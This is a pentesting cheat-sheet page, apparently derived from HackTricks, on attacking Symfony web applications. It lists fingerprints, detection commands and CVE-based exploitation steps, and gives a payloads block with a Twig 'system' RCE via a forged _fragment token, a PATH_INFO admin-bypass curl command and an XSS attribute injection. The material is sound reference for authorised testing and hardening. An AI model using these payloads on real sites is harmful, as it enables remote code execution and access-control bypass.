# Symfony Framework Attacks

`network-services-pentesting/pentesting-web/symphony.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/symphony.md)

> Symfony apps (and Drupal/Shopware/Ibexa/OroCRM embedding its components) expose profiler/debug routes, APP_SECRET leaks that chain to _fragment Twig RCE, and a run of 2024-2026 CVEs spanning auth bypass, open redirect, process hijack, UX-component XSS and deserialization gadget chains.

## Fire when you see (fingerprints)
- Headers X-Powered-By: Symfony, X-Debug-Token, X-Debug-Token-Link
- Cookies sf_redirect, sf_session, MOCKSESSID
- Routes /_profiler, /_wdt/<token>, /_error/{code}.{_format}, /_fragment
- Legacy front-controllers /app_dev.php, /config.php, /config_dev.php
- Exposed /vendor/composer/installed.json, composer.json/lock revealing symfony/* versions
- /.env /.env.local /.env.prod leaking APP_SECRET/DB/SMTP/AWS
- /vendor/phpunit/phpunit/phpunit (PHPUnit RCE CVE-2017-9841)


## Detection
- curl -s https://target/vendor/composer/installed.json | jq to extract exact symfony/* versions (verify micro patch-level)
- Fetch /_profiler and /_wdt; check API responses for X-Debug-Token-Link then request /_profiler/<token> and review request/routing/log/security collectors
- GET vs HEAD on same protected route to test method-scoped-attribute skip
- Compare autocomplete search with % and _ wildcards for LIKE wildcard oracle
- nuclei -u https://target -t http/cves/2024/CVE-2024-50340.yaml (probes /_profiler/phpinfo?+--env=dev)
- ffuf/feroxbuster symfony.txt wordlist for /_fragment /_profiler /.env /.htaccess


## Exploitation
- APP_SECRET disclosure → _fragment Twig RCE (CVE-2019-18889 style): craft HMAC-SHA256 token over the query string, call /_fragment with template/filter/_format/globals to execute {{['id']|filter('system')}}
- CVE-2025-64500 PATH_INFO parsing drops leading / breaking /admin access control — curl -H 'PATH_INFO: admin/secret' https://target/index.php
- CVE-2024-50340 register_argc_argv=On + non-SAPI runtime: /?--env=prod flips APP_ENV/APP_DEBUG via argv
- CVE-2026-xxxx HEAD request processes GET action while skipping method-scoped #[IsGranted(methods:['GET'])]/#[IsSignatureValid]/#[IsCsrfTokenValid]
- UX Live Component checksum replay: HMAC signed without component name or props/propsFromParent slot → replay unchanged value+checksum into another component/slot
- UX Autocomplete wildcard oracle: unescaped % and _ passed to LIKE as bound values (data exposure, not SQLi)
- CVE-2025-47946 ux-twig/ux-live-component <2.25.1 render {{attributes}} unescaped → attribute injection/XSS
- CVE-2024-51736 Windows Process searches CWD before PATH → upload tar.exe/cmd.exe to writable web-root + trigger Process = command exec
- CVE-2026-24739 MSYS2/Git-Bash Process arg mangling: '=' unquoted → corrupted destructive paths (rmdir/del)
- Symfony 1 phpggc gadget chain (sfNamespacedParameterHolder) via unserialize/phar:// file-upload endpoints
- RCE via exposed bin/console (php-fpm/CLI): cache:clear then plant malicious Twig in cache dir


## Escalation
- Exposed /_profiler ≤3.4 leaks APP_SECRET → _fragment RCE
- Local file/APP_SECRET read → forged signed URLs / _fragment
- Attribute injection XSS in admin CMS/email builder → stored script injection


## Bypasses
- PATH_INFO normalization bypasses /admin access-control rules (CVE-2025-64500)
- HEAD bypasses method-scoped controller checks (process GET logic, skip auth)
- CVE-2024-50345 special chars in URI not validated like browsers → open redirect
- Twig sandbox nl2br bypass (CVE-2023-46734) in user-controlled templates
- Session fixation CVE-2023-46733: guard reused session ID after login


## Payloads
```
hmac.new(bytes.fromhex(secret), qs.encode(), sha256).hexdigest() over template=@app/404.html.twig&filter=raw&_format=html&_locale=en&globals[cmd]=id → GET /_fragment?...&_token=<hmac>
{{['id']|filter('system')}} (Twig RCE)
curl -i -H 'PATH_INFO: admin/secret' https://target/index.php
/?--env=prod (argv env override)
<live:button {{ attributes|merge({'onclick':'alert(1)'}) }} />
E:/=tmp/delete (MSYS2 Process arg mangling)
```


## Tools
- ambionics/symfony-exploits (secret-fragment RCE, debug-route discovery)
- phpggc (Symfony 1/2 gadget chains)
- sf-encoder (Go _fragment HMAC helper)
- nuclei (CVE-2024-50340 template)
- cewl + symfony-secret-bruteforce.py (weak APP_SECRET)
- Wappalyzer/BuiltWith/ffuf


## Notes
- 5.4 LTS EOL Nov 2025; 7.4 new LTS until Nov 2029 — always verify exact micro patch-level, many 2024-26 advisories fixed only in micro releases.
- Finding one profiler token does not prove access to other profiles; a restricted profiler denies both search page and token URLs.
- HEAD has no body — confirm the method-skip lead via response headers or an authorized reversible side effect, and distinguish from a web server answering HEAD without invoking the controller.
- UX Autocomplete is public by default (security=>false); check searchable_fields for sensitive properties.
- Hardening: never deploy APP_ENV=dev/APP_DEBUG=1 to prod; block /_profiler //_wdt //app_dev.php; keep secrets out of document-root.


## Related
- php-deserialization-+-autoload-classes
- 403-and-401-bypasses (HTTP-verb fuzzing)
- idor.md (search-index oracle)
- nextjs.md

